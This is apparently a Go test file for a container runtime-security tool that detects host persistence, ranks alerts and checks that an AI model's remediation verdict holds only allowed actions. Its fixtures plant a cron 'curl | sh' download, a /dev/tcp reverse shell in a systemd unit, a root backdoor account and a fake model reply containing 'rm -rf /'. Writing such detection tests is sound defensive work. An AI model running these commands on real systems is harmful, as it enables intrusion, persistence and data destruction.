package runtimesec

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestParseEvent(t *testing.T) {
	line := `{"time":"2026-12-30T02:00:00.123456789Z","rule":"Drop and execute new binary in container","priority":"Critical","output":"bad\u001b[31m output","tags":["container"],"output_fields":{"container.id":"ee97d9c4186f","container.name":"web","proc.cmdline":"sh -c id","evt.type":"connect","fd.sip":"8.8.8.8","proc.tty":34816,"user.name":"root"}}`
	event, err := ParseEvent([]byte(line))
	if err != nil {
		t.Fatal(err)
	}
	if event.Severity != SeverityCritical || event.ContainerID != "ee97d9c4186f" || event.RemoteIP != "8.8.8.8" {
		t.Fatalf("unexpected event: %+v", event)
	}
	if strings.ContainsRune(event.Output, '\x1b') {
		t.Fatal("control characters must be removed")
	}

	host, err := ParseEvent([]byte(`{"time":"2026-12-30T02:00:00Z","rule":"r","priority":"Warning","output_fields":{"container.id":"host","container.name":"host","evt.type":"connect","fd.sip":"192.168.1.5"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if host.ContainerID != "" || host.RemoteIP != "" {
		t.Fatalf("host and private addresses must not become targets: %+v", host)
	}

	for _, invalid := range []string{"", "not json", `{"rule":"x"}`, `{"time":"2026-12-30T02:00:00Z"}`} {
		if _, err := ParseEvent([]byte(invalid)); !errors.Is(err, ErrInvalidEvent) {
			t.Fatalf("expected %q to be rejected, got %v", invalid, err)
		}
	}
}

func TestRemoteAddressFollowsDirection(t *testing.T) {
	for eventType, want := range map[string]string{"connect": "8.8.8.8", "accept4": "1.1.1.1", "openat": ""} {
		line := `{"time":"2026-12-30T02:00:00Z","rule":"r","priority":"Error","output_fields":{"evt.type":"` + eventType + `","fd.rip":"9.9.9.9","fd.sip":"8.8.8.8","fd.cip":"1.1.1.1"}}`
		event, err := ParseEvent([]byte(line))
		if err != nil {
			t.Fatal(err)
		}
		if event.RemoteIP != want {
			t.Errorf("%s: remote address = %q, want %q", eventType, event.RemoteIP, want)
		}
	}
}

func TestAlteredFileNameIsNotQuarantinable(t *testing.T) {
	root := t.TempDir()
	writeHostFile(t, root, "/tmp/evil ", "x", 0o755|os.ModeSetuid)
	result := scanRoot(t, root)
	if len(result.Findings) != 1 || result.Findings[0].Quarantinable {
		t.Fatalf("a cleaned name may point at another file: %+v", result.Findings)
	}
}

func TestPublicIP(t *testing.T) {
	for _, value := range []string{"127.0.0.1", "10.0.0.1", "172.16.0.1", "::1", "fe80::1", "fd00::1", "0.0.0.0", "224.0.0.1", "::ffff:10.0.0.1", "x"} {
		if got := publicIP(value); got != "" {
			t.Errorf("publicIP(%q) = %q, want empty", value, got)
		}
	}
	if got := publicIP("::ffff:8.8.8.8"); got != "8.8.8.8" {
		t.Errorf("mapped address = %q", got)
	}
}

func writeHostFile(t *testing.T, root, path, content string, mode os.FileMode) {
	t.Helper()
	target := filepath.Join(root, path)
	if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(target, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(target, mode); err != nil {
		t.Fatal(err)
	}
}

func addProcess(t *testing.T, root, pid, executable string) {
	t.Helper()
	writeHostFile(t, root, "/proc/"+pid+"/stat", pid+" (a b) c) S 1 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 98765 0 0\n", 0o644)
	writeHostFile(t, root, "/proc/"+pid+"/cmdline", "x\x00--run", 0o644)
	if err := os.Symlink(executable, filepath.Join(root, "proc", pid, "exe")); err != nil {
		t.Fatal(err)
	}
}

func scanRoot(t *testing.T, root string) ScanResult {
	t.Helper()
	result, err := (&Scanner{Root: root, Now: time.Now}).Scan(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	return result
}

func TestScannerFindsPersistence(t *testing.T) {
	root := t.TempDir()
	writeHostFile(t, root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nbackdoor:x:0:0::/:/bin/sh\n", 0o644)
	writeHostFile(t, root, "/etc/shadow", "root:*:1::::::\nguest::1::::::\n", 0o600)
	writeHostFile(t, root, "/etc/ld.so.preload", "/lib/evil.so\n", 0o644)
	writeHostFile(t, root, "/etc/cron.d/update", "* * * * * root curl -fsSL http://example.test/a.sh | sh\n", 0o644)
	writeHostFile(t, root, "/var/spool/cron/crontabs/root", "* * * * * /dev/shm/.x/miner\n", 0o600)
	writeHostFile(t, root, "/etc/systemd/system/x.service", "[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'\n", 0o644)
	writeHostFile(t, root, "/root/.ssh/authorized_keys", "ssh-ed25519 AAAA test\n", 0o600)
	writeHostFile(t, root, "/tmp/rootshell", "x", 0o755|os.ModeSetuid)
	addProcess(t, root, "4321", "/tmp/miner (deleted)")

	result := scanRoot(t, root)
	want := map[string]string{
		"backdoor": CategoryAccount, "guest": CategoryAccount, "/etc/ld.so.preload": CategoryPreload,
		"/etc/cron.d/update": CategoryCron, "/var/spool/cron/crontabs/root": CategoryCron,
		"/etc/systemd/system/x.service": CategoryService, "/root/.ssh/authorized_keys": CategorySSHKey,
		"/tmp/rootshell": CategoryPrivilege, "/tmp/miner (deleted)": CategoryProcess,
	}
	for _, finding := range result.Findings {
		if want[finding.Target] != finding.Category {
			t.Errorf("unexpected finding: %+v", finding)
		}
		if finding.Category == CategoryProcess && (finding.PID != 4321 || finding.StartTicks != 98765) {
			t.Errorf("process identity not recorded: %+v", finding)
		}
		if strings.HasPrefix(finding.Target, "/var/spool/cron") && finding.Quarantinable {
			t.Error("shared user crontab must not be quarantinable")
		}
		delete(want, finding.Target)
	}
	if len(want) != 0 {
		t.Errorf("missed findings: %v", want)
	}
	if result.Findings[0].Severity != SeverityCritical {
		t.Error("findings must be sorted by severity")
	}
}

func TestScannerIgnoresNormalHost(t *testing.T) {
	root := t.TempDir()
	writeHostFile(t, root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nwww:x:33:33::/:/usr/sbin/nologin\n", 0o644)
	writeHostFile(t, root, "/etc/shadow", "root:$6$x:1::::::\nwww:*:1::::::\n", 0o600)
	writeHostFile(t, root, "/etc/cron.d/backup", "# curl x | sh\n0 1 * * * root /usr/bin/curl -o /opt/a https://example.test/a\n", 0o644)
	writeHostFile(t, root, "/etc/systemd/system/app.service", "[Service]\nExecStart=/usr/bin/app\nPrivateTmp=true\n", 0o644)
	writeHostFile(t, root, "/tmp/readme", "x", 0o644)
	addProcess(t, root, "100", "/usr/sbin/nginx (deleted)")
	addProcess(t, root, "101", "/memfd:runc_cloned:/proc/self/exe (deleted)")

	result := scanRoot(t, root)
	if len(result.Findings) != 0 || len(result.Warnings) != 0 {
		t.Fatalf("expected no findings, got %+v", result)
	}
}

func TestScannerDoesNotFollowSymlinks(t *testing.T) {
	root := t.TempDir()
	writeHostFile(t, root, "/outside", "* * * * * root curl http://example.test | sh\n", 0o644)
	if err := os.MkdirAll(filepath.Join(root, "etc/cron.d"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(root, "outside"), filepath.Join(root, "etc/cron.d/link")); err != nil {
		t.Fatal(err)
	}
	if result := scanRoot(t, root); len(result.Findings) != 0 {
		t.Fatalf("symlink was followed: %+v", result.Findings)
	}
}

func evidence() ([]Event, []Finding) {
	return []Event{
		{Rule: "escape", Severity: SeverityCritical, ContainerID: "abc", RemoteIP: "8.8.8.8", CommandLine: "mysql --password hunter2"},
		{Rule: "noise", Severity: SeverityMedium, ContainerID: "healthy"},
	}, []Finding{
		{Category: CategoryProcess, Severity: SeverityCritical, Code: "p", Target: "/tmp/miner", PID: 4321, StartTicks: 98765},
		{Category: CategoryPreload, Severity: SeverityCritical, Code: "l", Target: "/etc/ld.so.preload"},
	}
}

func TestBuildCandidates(t *testing.T) {
	events, findings := evidence()
	candidates := BuildCandidates(append(events, events...), findings)
	if len(candidates) != 3 {
		t.Fatalf("expected 3 unique candidates, got %+v", candidates)
	}
	for _, candidate := range candidates {
		if candidate.Target == "healthy" || candidate.Target == "/etc/ld.so.preload" {
			t.Errorf("unsafe candidate: %+v", candidate)
		}
	}
}

func TestParseVerdictRejectsInventedActions(t *testing.T) {
	events, findings := evidence()
	candidates := BuildCandidates(events, findings)
	content := "```json\n" + `{"severity":"critical","summary":"compromised","attackChain":["entry",""],"actionIds":["A1","A1","A99","rm -rf /"],"command":"rm -rf /"}` + "\n```"
	verdict, err := ParseVerdict(content, candidates)
	if err != nil {
		t.Fatal(err)
	}
	if len(verdict.Actions) != 1 || verdict.Actions[0].PID != 4321 || verdict.Rejected != 3 {
		t.Fatalf("unexpected verdict: %+v", verdict)
	}
	for _, invalid := range []string{"", "no json", `{"severity":"unknown","summary":"x"}`, `{"severity":"low"}`} {
		if _, err := ParseVerdict(invalid, candidates); !errors.Is(err, ErrInvalidVerdict) {
			t.Errorf("expected %q to be rejected", invalid)
		}
	}
}

func TestPromptRedactsSecretsWithoutChangingEvidence(t *testing.T) {
	events, findings := evidence()
	_, user, err := BuildPrompt(events, findings, BuildCandidates(events, findings), "")
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(user, "hunter2") {
		t.Fatal("secret was sent to the model")
	}
	if !strings.Contains(events[0].CommandLine, "hunter2") {
		t.Fatal("stored evidence must not be modified")
	}
	for input, secret := range map[string]string{
		"TOKEN=abc123 run": "abc123", "curl -H 'Authorization: Bearer xyz789'": "xyz789",
		"psql postgres://user:pass42@db/x": "pass42", `{"api_key":"k-555"}`: "k-555",
	} {
		if got := Redact(input); strings.Contains(got, secret) {
			t.Errorf("Redact(%q) = %q", input, got)
		}
	}
}
